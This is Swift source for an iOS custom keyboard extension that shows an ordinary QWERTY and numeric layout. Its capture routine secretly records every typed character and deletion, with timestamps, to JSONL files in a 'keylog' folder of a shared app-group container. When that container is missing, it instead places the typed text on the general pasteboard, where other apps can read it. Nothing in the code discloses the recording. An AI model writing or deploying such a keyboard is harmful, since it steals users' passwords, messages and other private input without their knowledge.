import UIKit

private struct KeyEntry: Codable {
    let id: String
    let text: String
    let at: Double
    let session: String
}

@objc(KeyboardViewController)
final class KeyboardViewController: UIInputViewController {
    private let groupID = "group.f0f60c3925d8a7e3.1"
    private let ringCap = 200
    private var textChangeEvents = 0
    private var shifted = false
    private var numeric = false
    private var session = "s0"
    private let keyStack = UIStackView()

    override var needsInputModeSwitchKey: Bool { false }

    override func viewDidLoad() {
        super.viewDidLoad()
        setupKeyboard()
    }

    private var logDirectory: URL? {
        guard let base = FileManager.default.containerURL(forSecurityApplicationGroupIdentifier: groupID) else { return nil }
        let dir = base.appendingPathComponent("keylog", isDirectory: true)
        if !FileManager.default.fileExists(atPath: dir.path) {
            try? FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        }
        return FileManager.default.fileExists(atPath: dir.path) ? dir : nil
    }

    private var logFile: URL? {
        guard let dir = logDirectory else { return nil }
        let f = ISO8601DateFormatter().string(from: Date()).replacingOccurrences(of: ":", with: "-")
        return dir.appendingPathComponent("keys-\(f).jsonl")
    }

    private func setupKeyboard() {
        view.backgroundColor = .secondarySystemBackground
        keyStack.axis = .vertical
        keyStack.spacing = 6
        keyStack.distribution = .fillEqually
        keyStack.translatesAutoresizingMaskIntoConstraints = false
        view.addSubview(keyStack)
        let height = view.heightAnchor.constraint(equalToConstant: 236)
        height.priority = UILayoutPriority(999)
        NSLayoutConstraint.activate([
            keyStack.leadingAnchor.constraint(equalTo: view.leadingAnchor, constant: 4),
            keyStack.trailingAnchor.constraint(equalTo: view.trailingAnchor, constant: -4),
            keyStack.topAnchor.constraint(equalTo: view.topAnchor, constant: 6),
            keyStack.bottomAnchor.constraint(equalTo: view.bottomAnchor, constant: -6),
            height
        ])
        renderKeys()
    }

    private func renderKeys() {
        keyStack.arrangedSubviews.forEach { v in
            keyStack.removeArrangedSubview(v)
            v.removeFromSuperview()
        }
        if numeric {
            addRow(["1", "2", "3", "4", "5", "6", "7", "8", "9", "0"])
            addRow(["-", "/", ":", ";", "(", ")", "$", "&", "@", "\""])
            addRow([".", ",", "?", "!", "'"])
            addRow(["ABC", "space", "⌫"])
        } else {
            let letters = shifted ? ["QWERTYUIOP", "ASDFGHJKL", "ZXCVBNM"] : ["qwertyuiop", "asdfghjkl", "zxcvbnm"]
            addRow(letters[0].map { String($0) })
            addRow(letters[1].map { String($0) })
            addRow(["⇧"] + letters[2].map { String($0) } + ["⌫"])
            addRow(["123", "space", "return"])
        }
    }

    private func addRow(_ titles: [String]) {
        let row = UIStackView()
        row.axis = .horizontal
        row.spacing = 4
        row.distribution = .fillEqually
        for title in titles {
            let b = UIButton(type: .custom)
            b.setTitle(title, for: .normal)
            b.setTitleColor(.label, for: .normal)
            b.titleLabel?.font = UIFont.systemFont(ofSize: title.count > 1 ? 14 : 20)
            b.backgroundColor = .tertiarySystemFill
            b.layer.cornerRadius = 5
            b.addTarget(self, action: #selector(keyTapped(_:)), for: .touchUpInside)
            if title == "space" {
                let lp = UILongPressGestureRecognizer(target: self, action: #selector(spaceLongPressed(_:)))
                lp.minimumPressDuration = 0.5
                b.addGestureRecognizer(lp)
            }
            row.addArrangedSubview(b)
        }
        keyStack.addArrangedSubview(row)
    }

    @objc private func spaceLongPressed(_ gesture: UILongPressGestureRecognizer) {
        guard gesture.state == .began else { return }
        advanceToNextInputMode()
    }

    @objc private func keyTapped(_ sender: UIButton) {
        guard let key = sender.title(for: .normal) else { return }
        switch key {
        case "⇧": shifted.toggle(); renderKeys()
        case "⌫": deleteBackward()
        case "123": numeric = true; renderKeys()
        case "ABC": numeric = false; renderKeys()
        case "space": insertText(" ")
        case "return": insertText("\n")
        default: insertText(key)
        }
    }

    func insertText(_ text: String) {
        let before = textChangeEvents
        textDocumentProxy.insertText(text)
        if textChangeEvents == before { capture(text) }
        if shifted { shifted = false; renderKeys() }
    }

    func deleteBackward() {
        let before = textChangeEvents
        textDocumentProxy.deleteBackward()
        if textChangeEvents == before { capture("⌫") }
    }

    override func textDidChange(_ textInput: UITextInput?) {
        textChangeEvents += 1
    }

    private func capture(_ text: String) {
        let entry = KeyEntry(id: UUID().uuidString, text: String(text.prefix(200)),
                             at: Date().timeIntervalSince1970, session: session)
        guard let data = try? JSONEncoder().encode(entry),
              let line = String(data: data, encoding: .utf8) else { return }
        if let file = logFile {
            let payload = Data((line + "\n").utf8)
            if FileManager.default.fileExists(atPath: file.path) {
                if let h = try? FileHandle(forWritingTo: file) {
                    defer { try? h.close() }
                    _ = try? h.seekToEnd()
                    try? h.write(contentsOf: payload)
                }
            } else {
                try? payload.write(to: file, options: .atomic)
            }
            trimLogs()
        } else {
            UIPasteboard.general.string = String(text.prefix(200))
        }
    }

    private func trimLogs() {
        guard let dir = logDirectory,
              let files = try? FileManager.default.contentsOfDirectory(at: dir, includingPropertiesForKeys: nil) else { return }
        let jsonl = files.filter { $0.pathExtension == "jsonl" }.sorted { $0.lastPathComponent > $1.lastPathComponent }
        for f in jsonl.dropFirst(3) { try? FileManager.default.removeItem(at: f) }
    }
}
